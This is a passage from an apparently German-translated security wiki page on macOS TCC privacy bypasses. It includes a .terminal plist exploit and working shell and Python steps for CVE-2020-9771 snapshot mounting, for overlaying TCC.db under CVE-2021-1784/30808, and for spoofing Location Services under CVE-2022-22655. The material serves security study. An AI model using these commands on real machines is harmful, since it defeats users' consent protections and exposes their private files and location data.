**`.terminal`** -Skripte sind Plist-Dateien wie diese, deren Schlüssel **`CommandString`** den auszuführenden Befehl enthält:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"> <plist version="1.0">
<dict>
    <key>CommandString</key>
    <string>cp ~/Desktop/private.txt /tmp/;</string>
    <key>ProfileCurrentVersion</key>
    <real>2.0600000000000001</real>
    <key>RunCommandAsShell</key>
    <false/>
    <key>name</key>
    <string>exploit</string>
    <key>type</key>
    <string>Window Settings</string>
</dict>
</plist>
```

Eine Anwendung könnte ein Terminal-Skript an einem Ort wie /tmp schreiben und es mit einem Befehl wie diesem starten:

```objectivec
// Write plist in /tmp/tcc.terminal
[...]
NSTask *task = [[NSTask alloc] init];
NSString * exploit_location = @"/tmp/tcc.terminal";
task.launchPath = @"/usr/bin/open";
task.arguments = @[@"-a", @"/System/Applications/Utilities/Terminal.app",
exploit_location]; task.standardOutput = pipe;
[task launch];
```

## <span class="translation-source-anchor" id="by-mounting"></span>Durch Einhängen

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 – TCC-Umgehung und Rechteausweitung durch mount_apfs

**Jeder Benutzer** (auch Benutzer ohne besondere Berechtigungen) kann einen Time-Machine-Snapshot erstellen und einhängen und auf **ALLE Dateien** dieses Snapshots zugreifen.\
Die **einzige erforderliche Berechtigung** besteht darin, dass die verwendete Anwendung (z. B. `Terminal`) über **vollen Festplattenzugriff** (FDA) (`kTCCServiceSystemPolicyAllfiles`) verfügt, der von einem Administrator gewährt werden muss.<sup>[[2]](#references)</sup>

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

Eine ausführlichere Erklärung findet sich [**im Originalbericht**](https://theevilbit.github.io/posts/cve_2020_9771/).<sup>[[20]](#references)</sup>

### <span class="translation-source-anchor" id="cve-2021-1784--cve-2021-30808---mount-over-tcc-file"></span>CVE-2021-1784 und CVE-2021-30808 – Einhängen über eine TCC-Datei

Obwohl die TCC-Datenbankdatei geschützt ist, war es möglich, **das Verzeichnis mit einer neuen TCC.db-Datei zu überlagern** :

```bash
# CVE-2021-1784
## Mount over Library/Application\ Support/com.apple.TCC
hdiutil attach -owners off -mountpoint Library/Application\ Support/com.apple.TCC test.dmg

# CVE-2021-1784
## Mount over ~/Library
hdiutil attach -readonly -owners off -mountpoint ~/Library /tmp/tmp.dmg
```

```python
# This was the python function to create the dmg
def create_dmg():
    os.system("hdiutil create /tmp/tmp.dmg -size 2m -ov -volname \"tccbypass\" -fs APFS 1>/dev/null")
    os.system("mkdir /tmp/mnt")
    os.system("hdiutil attach -owners off -mountpoint /tmp/mnt /tmp/tmp.dmg 1>/dev/null")
    os.system("mkdir -p /tmp/mnt/Application\ Support/com.apple.TCC/")
    os.system("cp /tmp/TCC.db /tmp/mnt/Application\ Support/com.apple.TCC/TCC.db")
    os.system("hdiutil detach /tmp/mnt 1>/dev/null")
```

Den **vollständigen Exploit** finden Sie im [**Originalbericht**](https://theevilbit.github.io/posts/cve-2021-30808/).<sup>[[21]](#references)</sup>

### CVE-2024-40855

Wie im [Originalbericht](https://www.kandji.io/blog/macos-audit-story-part2) erläutert, wurde bei dieser CVE `diskarbitrationd` missbraucht.<sup>[[16]](#references)</sup>

Die Funktion `DADiskMountWithArgumentsCommon` aus dem öffentlichen Framework `DiskArbitration` führte die Sicherheitsprüfungen durch. Diese lassen sich jedoch umgehen, indem `diskarbitrationd` direkt aufgerufen wird, wodurch sich `../`-Elemente im Pfad und symbolische Links verwenden lassen.

Dadurch konnte ein Angreifer beliebige Datenträger an beliebigen Orten einhängen, auch über der TCC-Datenbank. Möglich war dies aufgrund der Berechtigung `com.apple.private.security.storage-exempt.heritable` von `diskarbitrationd`.

### ASR

Das Tool **`/usr/sbin/asr`** ermöglichte es, die gesamte Festplatte zu kopieren und an einem anderen Ort einzuhängen und dabei die TCC-Schutzmaßnahmen zu umgehen.

### <span class="translation-source-anchor" id="cve-2022-22655---location-services"></span>CVE-2022-22655 – Ortungsdienste

Ortungsdienste werden **nicht** wie die anderen Dienste in einer TCC-Datenbank gespeichert. Sie werden von `locationd` verwaltet, das eine eigene Zulassungsliste in **`/var/db/locationd/clients.plist`** führt:<sup>[[4]](#references)</sup>

```bash
# Requires FDA to read
sudo plutil -p /var/db/locationd/clients.plist | head -40
```

Jeder Eintrag ist dem Client (Bundle-ID oder ausführbarer Dateipfad) zugeordnet und enthält Felder wie `Authorized`, `BundleId`, `Executable` und `Registered`.<sup>[[4]](#references)</sup>

Die Datei `clients.plist` selbst wird durch Sandbox/TCC geschützt und kann nicht einmal als Root bearbeitet werden – **das Verzeichnis `/var/db/locationd/` war jedoch nicht vor dem Einhängen geschützt**. Ein Angreifer mit Root-Rechten konnte also ein Image erstellen, das eine eigene `clients.plist` enthält (in der seine Binärdatei als `Authorized` markiert ist), dieses über das Verzeichnis einhängen und `locationd` neu starten, damit die gefälschte Zulassungsliste wirksam wird.<sup>[[3]](#references)</sup>

> [!TIP]
> Dies ist dasselbe Muster wie bei den oben beschriebenen TCC-Umgehungen mit `hdiutil`/`mount`: Die *Datei* ist geschützt, aber das *Verzeichnis, in dem sie liegt* nicht. Daher ersetzt man das gesamte Verzeichnis statt der Datei.

## <span class="translation-source-anchor" id="by-startup-apps"></span>Über Startprogramme


{{#ref}}
../../../../macos-auto-start-locations.md
{{#endref}}

## <span class="translation-source-anchor" id="by-grep"></span>Über grep

In mehreren Fällen speichern Dateien vertrauliche Informationen wie E-Mail-Adressen, Telefonnummern und Nachrichten an ungeschützten Speicherorten (was bei Apple als Sicherheitslücke gilt).

<figure><img src="../../../../../images/image (474).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="synthetic-clicks"></span>Synthetische Klicks

Das funktioniert nicht mehr, aber [**früher hat es funktioniert**](https://twitter.com/noarfromspace/status/639125916233416704/photo/1):

<figure><img src="../../../../../images/image (29).png" alt=""><figcaption></figcaption></figure>

Eine weitere Methode mit [**CoreGraphics-Ereignissen**](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf):<sup>[[17]](#references)</sup>

<figure><img src="../../../../../images/image (30).png" alt="" width="563"><figcaption></figcaption></figure>



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [CVE-2020–9934: Umgehung des macOS-Frameworks „Transparenz, Einwilligung und Kontrolle“ (TCC)](https://medium.com/@mattshockl/cve-2020-9934-bypassing-the-os-x-transparency-consent-and-control-tcc-framework-for-4e14806f1de8)
- [2] [Umgehung der macOS-TCC-Datenschutzvorkehrungen für Benutzer – versehentlich und absichtlich](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [3] [CVE-2022-22655 – Umgehung der TCC-Ortungsdienste (Originalbericht)](https://theevilbit.github.io/posts/cve-2022-22655/)
- [4] [Wo auf der Welt ist Carmen Sandiego: Missbrauch der Ortungsdienste unter macOS](https://slyd0g.medium.com/where-in-the-world-is-carmen-sandiego-abusing-location-services-on-macos-10e9f4eefb71)
- [5] [Jamf Threat Labs – CVE-2024-44131: TCC-Umgehung stiehlt Daten aus iCloud](https://www.jamf.com/blog/tcc-bypass-steals-data-from-icloud/)
- [6] [SQLite – `test_sqllog.c` (Umgebungsvariablen SQLITE_ENABLE_SQLLOG)](https://github.com/sqlite/sqlite/blob/master/src/test_sqllog.c)
- [7] [Apple – Berechtigung für DYLD-Umgebungsvariablen](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.cs.allow-dyld-environment-variables)
- [8] [The Eclectic Light Company – Notarisierung: die gehärtete Laufzeitumgebung](https://eclecticlight.co/2021/01/07/notarization-the-hardened-runtime/)
- [9] [In XCSSET-Schadsoftware entdeckte Zero-Day-TCC-Umgehung](https://www.jamf.com/blog/zero-day-tcc-bypass-discovered-in-xcsset-malware/)
- [10] [OBTS v5.0: „Was auf deinem Mac passiert, bleibt in Apples iCloud?!“ – Wojciech Regula](https://www.youtube.com/watch?v=_6e2LhmxVc0)
- [11] [Neue macOS-Sicherheitslücke „powerdir“ könnte unbefugten Zugriff auf Benutzerdaten ermöglichen](https://www.microsoft.com/en-us/security/blog/2022/01/10/new-macos-vulnerability-powerdir-could-lead-to-unauthorized-user-data-access/)
- [12] [Home-Verzeichnis ändern und TCC umgehen, auch bekannt als CVE-2020-27937](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [13] [Musik abspielen und TCC umgehen, auch bekannt als CVE-2020-29621](https://wojciechregula.blog/post/play-the-music-and-bypass-tcc-aka-cve-2020-29621/)
- [14] [Wie man einen (Fire)fox ausraubt](https://wojciechregula.blog/post/how-to-rob-a-firefox/)
- [15] [CVE-2023-26818 – TCC mit Telegram unter macOS umgehen](https://danrevah.github.io/2023/05/15/CVE-2023-26818-Bypass-TCC-with-Telegram/)
- [16] [Kandji – Apple-Schwachstellen aufdecken: Audit von diskarbitrationd und storagekitd, Teil 2](https://www.kandji.io/blog/macos-audit-story-part2)
- [17] [Patrick Wardle – Objective by the Sea v2.0: Synthetische Klicks und CoreGraphics-Ereignis-Taps](https://objectivebythesea.org/v2/talks/OBTS_v2_Wardle.pdf)
- [18] [breakpointHQ/TCC-ClickJacking – Machbarkeitsnachweis](https://github.com/breakpointHQ/TCC-ClickJacking)
- [19] [Stack Overflow – Umgebungsvariablen unter OS X festlegen](https://stackoverflow.com/questions/135688/setting-environment-variables-on-os-x/3756686#3756686)
- [20] [theevilbit – CVE-2020-9771: TCC-Umgehung und Rechteausweitung mit mount_apfs](https://theevilbit.github.io/posts/cve_2020_9771/)
- [21] [theevilbit – CVE-2021-30808: TCC umgehen, indem die TCC-Datenbank überlagert wird](https://theevilbit.github.io/posts/cve-2021-30808/)
- [22] [Über 20 Möglichkeiten, die Datenschutzmechanismen von macOS zu umgehen](https://www.youtube.com/watch?v=W9GxnP8c8FU)
- [23] [Überzeugender Sieg gegen TCC – über 20 NEUE Möglichkeiten, die Datenschutzmechanismen von macOS zu umgehen](https://www.youtube.com/watch?v=a9hsxPdRxsY)
- [24] [Von Spotlight zu Apple Intelligence – Einen 0-Day ausnutzen, um die Daten zu stehlen, die die macOS-KI antreiben](https://objective-see.org/blog/blog_0x81.html)
{{#include ../../../../../banners/hacktricks-training.md}}
